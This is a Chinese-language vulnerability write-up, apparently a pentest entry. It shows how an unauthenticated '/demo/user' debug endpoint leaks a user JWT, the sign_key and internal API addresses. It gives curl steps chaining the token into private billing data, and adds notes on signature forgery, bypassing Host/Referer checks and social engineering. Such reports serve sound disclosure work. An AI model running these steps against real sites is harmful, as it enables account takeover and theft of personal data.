# /demo/user 未认证导出用户 JWT + 站点 sign_key（vuln_class: unauthorized）

## 0. 一句话原理
Demo 控制器里残留的调试动作 `/demo/user`，内部自己向内网 `http://<内网IP>:<port>/api/user/checkUser`
发起带签名/加密信封的调用，并把「请求参数 → 签名 → 密文 → 明文结果」全过程用
Xdebug var_dump 打到页面上。于是匿名者一个 GET 就拿到：
- 一个后台用户（demo 用户）的完整资料：
- 一枚**现场签发的 HS256 用户 JWT**：
- 站点 **sign_key**、`encode_sign`（md5 中间值）、完整请求体密文、**内网 API 真实地址:端口**。

与「/demo/connect 未认证内网 API 代理」条目的关系：同一套 Demo 控制器、同一个后端；
那条是"任意内部 API 的通用代理"，本条是"单请求直给凭据"的更短路径 —— 不需要 `url=` 参数。
把两者串起来 = 零认证 → 用户 JWT → 该用户私有数据。

## 1. 前置条件
- `/demo/user` 对外可达（本例 openresty/1.21.4.3 反代到 PHP）。
- 服务端 `app_debug=true` 且装了 Xdebug（否则看不到 var_dump，只能试其它变体）。
- 无需账号、Cookie、Authorization、CSRF token。
- 本机若有系统代理，curl 加 `--noproxy '*'`，否则可能落到 CDN/站点首页造成假阴性。

## 2. 复现（两步）
### 2.1 取 JWT
```bash
curl -sS --noproxy '*' "http://<HOST>/demo/user" -o demo_user.html -w '%{http_code} %{size_download}\n'
grep -oE 'eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' demo_user.html | head -1
```
期望 200，`demo_user.html` 中含：
```
/home/<site>/app/controller/Demo.php:595:string '<6字符 sign_key>' (length=6)
/home/<site>/app/controller/Demo.php:596:array (size=3)
  'token' => string 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6PFVJRD4sImNyZWF0ZWRfYXQiOjxUUz59.<sig>' (length=133)
  'timestamp' => int <TS>
  'system' => int 1
...
/home/<site>/app/controller/Demo.php:608:string '{"token":"eyJ...","timestamp":<TS>,"system":1,"encode_sign":"<32hex>"}'
...
/home/<site>/app/controller/Demo.php:617:string 'http://<内网IP>:<port>/api/user/checkUser'
... 解密后的用户资料：
Array ( [data] => Array ( [id] => <UID> [username] => <手机号/账号> [vip_level] => 1 ... [token] => <JWT> ) )
```

JWT payload（base64url 解开）：
```json
{"id": <UID>, "created_at": <TS>}
```
`created_at` 每次请求都刷新 → 是**现场签发**的有效凭据，不是写死的公开串。

### 2.2 证明凭据真实有效（只读，别做写操作）
```bash
TOK='<上一步的 JWT>'
curl -sS --noproxy '*' -G "http://<HOST>/demo/connect" \
  --data-urlencode "url=user/bill" \
  --data-urlencode "passData[site]=1" \
  --data-urlencode "passData[token]=$TOK" \
  --data-urlencode "passData[id]=<UID>"
```
期望：解密后为该 UID 的充值/购买流水数组（按 `month` 分组，每笔含 `order_id/amount/goods_type/order_time`），非空。
> `passData[id]` 必须与 token 内 `id` 一致，否则返回空数组（会被误判成 token 无效）。

## 3. 判据（怎么算成立）
1. 零 Cookie / 零 Authorization 请求 `/demo/user` 返回 200 且页面出现 JWT 字符串；
2. JWT 三段 HS256 结构，payload 中 `id` 与页面 `username` 属同一用户；
3. 用该 JWT 调 `user/bill`（经同站 `/demo/connect`）返回该用户非空私有数据；
4. 对照：不带 token 调 `user/checkUser` 返回业务错误码「还未登录」→ 证明这是凭据，不是公开数据。

## 4. 同页附带的二次利用面
- **sign_key 泄露**（6 字符）+ `encode_sign` 计算前后的字符串/密文全部可见 → 可离线还原文
  签名与 AES 信封算法，之后直接构造请求打内网 API，不再依赖 `/demo/connect` 的 server-side 转发。
- **内网 API 基址+端口** 从 Xdebug 行直接读到，比端口扫描可靠（本次为 `172.247.x.x:8900`）。
- 用户资料字段（`username`=手机号、`vip_level`、`custom_url`、`group_url`）可直接用于社工/横向。

## 5. 失败与边界
| 现象 | 原因 / 处理 |
|---|---|
| 404 或白页 | Demo 路由已下线，或被前置按 Host/Referer 拦；补 `Host: <站点域名>`、`Referer: http://<HOST>/` 再试 |
| 200 但无 `xdebug-var-dump` | `app_debug`/Xdebug 关闭；改用 `/demo/connect?url=user%2FcheckUser&passData[site]=1` |
| 有 token 但 `user/bill` 为空 | `passData[id]` 与 JWT `id` 不一致，或 token 的 `created_at` 太老已过期（重取一枚） |
| 返回站点首页 HTML | 本机系统代理拦截，加 `--noproxy '*'` |
| 想自造 token | 不可行：真 HS256 签名，`alg=none` 被拒；只能从该页面拿 |

## 6. 脱敏说明
真实手机号、JWT、sign_key 均已替换为 `<REDACTED>` / `<...>` 占位；复现时由目标页面现场返回。
